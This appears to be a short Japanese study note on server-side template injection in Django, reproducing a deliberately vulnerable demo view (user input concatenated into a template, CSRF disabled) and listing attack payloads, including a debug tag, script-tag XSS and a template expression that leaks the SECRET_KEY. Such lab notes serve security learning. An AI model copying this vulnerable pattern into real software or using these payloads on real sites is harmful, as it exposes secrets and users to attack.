# サーバーサイドテンプレートインジェクション

## 脆弱なソースコード　（python django)

https://github.com/DiogoMRSilva/websitesVulnerableToSSTI/tree/master/python/python-django/src/site

- server/views.py

```
from django.http import HttpResponse
#from django import Engine

from django.template import Engine
from django.template import Context, Template
from django.template import RequestContext
#to disable csrf check
from django.views.decorators.csrf import csrf_exempt


@csrf_exempt
def index(request):
    person = request.POST.get('name', "")
    if person == "":
        person = request.GET.get('name', "")

    template_code = '<!DOCTYPE html><html><body>\
    <form action="/" method="post">\
      First name:<br>\
      <input type="text" name="name" value="">\
      <input type="submit" value="Submit">\
    </form><h2>Hello '+person+'</h2></body></html>'

    engine = Engine()
    template = engine.from_string(template_code=template_code)
    context = RequestContext(request)
    context.push({"name": "Adrian"})
    return HttpResponse(template.render(context))
```

Dockerfile
```
FROM python:3
COPY src/ /home
RUN pip3 install django
```

## 攻撃する方法

`{% debug %}`

`{{csrf_token}}` みたいにdebugに出てくる項目を

`{{ '<script>alert(3)</script>' }}`

`{{ '<script>alert(3)</script>' | safe }}`

`{{settings.SECRET_KEY}}`

## 参考

https://github.com/Lifars/davdts
